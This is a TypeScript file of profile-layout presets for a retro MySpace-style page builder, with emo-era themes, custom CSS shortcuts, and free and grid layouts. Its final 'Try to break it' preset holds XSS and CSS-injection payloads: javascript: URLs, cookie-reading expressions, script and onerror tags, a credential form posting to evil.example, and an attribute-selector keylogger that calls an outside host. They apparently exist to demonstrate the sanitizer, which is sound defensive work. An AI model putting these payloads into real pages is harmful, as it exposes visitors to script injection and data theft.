import type { Layout } from "../src/model.js";

const classicBoxes = (extra: Partial<Layout> = {}): Layout => ({
  version: 1,
  theme: {},
  containers: [
    { id: "me", type: "header", placement: { column: "full" } },
    { id: "song", type: "music-player", props: { track: "media:song", song: "Helena", artist: "My Chemical Romance", autoplay: true } },
    { id: "contact", type: "contact" },
    { id: "likes", type: "interests", props: { general: "drawing on my converse, staying up way too late", music: "MCR, Taking Back Sunday, The Used, Brand New", movies: "Donnie Darko, Napoleon Dynamite", books: "Perks of Being a Wallflower" } },
    {
      id: "elsewhere",
      type: "links",
      props: {
        items: [
          { label: "my art blog", url: "https://example.org/art" },
          { label: "my zine", url: "https://example.org/zine" },
          { label: "buy my stickers!!", url: "https://bit.ly/stickershop" },
          { label: "tip jar", url: "https://ko-fi.com/xxemokidxx" },
        ],
      },
    },
    {
      id: "about",
      type: "blurbs",
      placement: { column: "right" },
      props: {
        aboutMe:
          '<p>hi!! im <b>xXEmoKidXx</b> <blink>rawr</blink></p><p>i like drawing, my friends, and screaming along in the car. <font color="#ff66cc">pink is my fav color</font> obviously.</p><p><img src="media:glitter" width="60"> <a href="https://example.org/zine">read my zine</a></p>',
        meet: "<marquee>anyone who knows every word to three cheers for sweet revenge</marquee>",
      },
    },
    { id: "video", type: "embed", placement: { column: "right" }, props: { provider: "youtube", id: "dQw4w9WgXcQ", label: "Click to play my fav video" } },
    { id: "friends", type: "top8", placement: { column: "right" } },
    { id: "wall", type: "comments", placement: { column: "right" }, props: { count: 4 } },
  ],
  ...extra,
});

export const PRESETS: Record<string, { label: string; layout: Layout }> = {
  free: {
    label: "Free placement (drag anything)",
    layout: {
      version: 1,
      canvas: { mode: "free", width: 960 },
      theme: { bg: "#1b0b2e", text: "#f3e8ff", link: "#ff9de2", accent: "#ffd166", "box-bg": "#2a1145", "box-border": "#ff9de2", "title-bg": "#ff4fb3", "title-text": "#ffffff", "label-bg": "#3b1960" },
      containers: [
        { id: "me", type: "header", placement: { x: 0, y: 0, w: 600, h: 200 }, style: { "border-radius": "14px" } },
        { id: "song", type: "music-player", placement: { x: 624, y: 0, w: 336, h: 132, rotate: 2 }, props: { track: "media:song", song: "Helena", artist: "My Chemical Romance" }, style: { "background-image": "url(media:glitter)" } },
        { id: "ticker", type: "marquee", placement: { x: 624, y: 152, w: 336, h: 48 }, props: { text: "~*~ thanks 4 the add!! ~*~ pc4pc ~*~", speed: 5 } },
        { id: "about", type: "blurbs", placement: { x: 0, y: 224, w: 440, h: 300 }, props: {
          aboutMe: "<p>hi!! drag me around, resize me, rotate me. <blink>rawr</blink></p><p>everything you do here is saved as a layout and checked like hand-written CSS.</p>",
          meet: "<p>people who still know their friends' top 8 by heart</p>",
        } },
        { id: "sticky", type: "box", title: "note to self", placement: { x: 464, y: 248, w: 220, h: 180, z: 2, rotate: -5 }, props: { html: "<p>buy more sharpies<br>finish the zine<br>call jess back</p>" }, style: { "background-color": "#fff3a8", color: "#3b2f00", "font-family": "Comic Sans MS, cursive", "box-shadow": "0 0 14px #ffd166" } },
        { id: "pic", type: "image", title: "me + the band", placement: { x: 712, y: 224, w: 248, h: 248, rotate: 3 }, props: { src: "media:me", alt: "me" } },
        { id: "friends", type: "top8", placement: { x: 0, y: 548, w: 600, h: 330 } },
        { id: "wall", type: "comments", placement: { x: 624, y: 496, w: 336, h: 382 }, props: { count: 3 } },
      ],
      css: `/* Free placement: every box above has an exact position.
   Drag boxes in the Design tab, or style them here. */
.box { rounded: 10px; }
.box > .title { text-glow: #ff4fb3; }
`,
    },
  },
  emo: {
    label: "Scene kid, 2006",
    layout: classicBoxes({
      theme: { bg: "#000", text: "#ddd", link: "#ff66cc", "box-bg": "#111", "box-border": "#ff66cc", "title-bg": "#330033", "label-bg": "#2a0022", accent: "#ff66cc" },
      css: `/* Normal CSS works. So do a few friendly shortcuts. */
body {
  background: #000 url(media:stars);
}

.box {
  rounded: 6px;              /* shortcut for border-radius */
  box-glow: #ff66cc;         /* soft glow around boxes */
}

.box > .title {
  font-family: "Comic Sans MS", cursive;
  text-glow: #ff66cc;
}

/* Box types work as selectors: top8, blurbs, music-player... */
top8 .friend img {
  border: 2px dashed #ff66cc;
  border-radius: 50%;
}

/* And every box you add has an id you can style: #song, #about... */
#song {
  glitter: url(media:glitter);
}

#song .song {
  color: #fff;
  font-size: 16px;
  blink: on;
}

.profile-info .name {
  rainbow-text: on;
  font-size: 32px;
}

@media (max-width: 640px) {
  .profile-info .name { font-size: 24px; }
}
`,
    }),
  },
  plain: {
    label: "No CSS (default look)",
    layout: classicBoxes({ css: "" }),
  },
  grid: {
    label: "Drag-and-drop grid",
    layout: {
      version: 1,
      canvas: { mode: "grid", columns: 12, rowHeight: 40, width: 960 },
      theme: { bg: "#e8f4ff", "box-border": "#33ccff", "title-bg": "#33ccff", link: "#0066cc" },
      containers: [
        { id: "me", type: "header", placement: { col: 1, row: 1, colSpan: 7, rowSpan: 4 } },
        { id: "song", type: "music-player", placement: { col: 8, row: 1, colSpan: 5, rowSpan: 3 }, props: { track: "media:song", song: "Sugar, We're Goin Down", artist: "Fall Out Boy" }, style: { "background-image": "url(media:glitter-blue)", color: "#fff" } },
        {
          id: "row",
          type: "group",
          placement: { col: 1, row: 5, colSpan: 12, rowSpan: 4 },
          props: { direction: "row", gap: 8 },
          children: [
            { id: "now", type: "box", title: "Currently", props: { html: "<p><b>Listening:</b> FOB on repeat<br><b>Reading:</b> Hitchhiker's Guide<br><b>Eating:</b> cold pizza</p>" }, style: { flex: "1" } },
            { id: "quote", type: "box", title: "Quote of the day", props: { html: "<blockquote><i>don't panic.</i></blockquote>" }, style: { flex: "1", transform: "rotate(-1.5deg)" } },
            { id: "pic", type: "image", title: "me + the band", props: { src: "media:me", alt: "me" }, style: { flex: "0 0 160px" } },
          ],
        },
        { id: "friends", type: "top8", placement: { col: 1, row: 9, colSpan: 8, rowSpan: 6 } },
        { id: "ticker", type: "marquee", placement: { col: 9, row: 9, colSpan: 4, rowSpan: 1 }, props: { text: "thanks 4 the add!!! ~*~ pc4pc ~*~", speed: 4 } },
        { id: "wall", type: "comments", placement: { col: 9, row: 10, colSpan: 4, rowSpan: 5 }, props: { count: 2 } },
      ],
      css: `/* Grid mode is what a drag-and-drop editor writes:
   each box has a placement and an optional style map.
   You can still add CSS on top. */
.box { border-width: 2px; rounded: 10px; }
#quote { background: #fffbe6; }
`,
    },
  },
  attack: {
    label: "Try to break it",
    layout: classicBoxes({
      css: `/* Every rule below is an attack. Check the Messages tab. */
@import url(https://evil.example/steal.css);
body { background: url(javascript:alert(1)); }
.box { behavior: url(https://evil.example/x.htc); }
.box { width: expression(alert(document.cookie)); }
.box { background: u\\72l(https://evil.example/escaped.png); }
.box { --x: url(https://tracker.example/pixel.gif); background-image: var(--x); }
p::after { content: "</style><script>alert(1)</script>"; }
input[value^="a"] { background: url(https://evil.example/keylog?a); }
.box .title { color: hotpink; }   /* this one is fine and stays */
`,
      containers: [
        { id: "about", type: "blurbs", props: {
          aboutMe: '<img src=x onerror="alert(1)"><script>alert(1)</script><iframe src="https://evil.example"></iframe><a href="javascript:alert(1)">click me</a><form action="https://evil.example"><input name=pw></form><p style="color:red;background:url(https://tracker.example/p.gif)">still styled, image copied</p>',
          meet: '<a href="https://bit.ly/stickershop">shortened store link</a> and <a href="https://example.org/art">a normal link</a>',
        } },
        { id: "video", type: "embed", props: { provider: "youtube", id: 'x" onload="alert(1)' } },
        { id: "Bad Id!", type: "box" },
      ],
    }),
  },
};
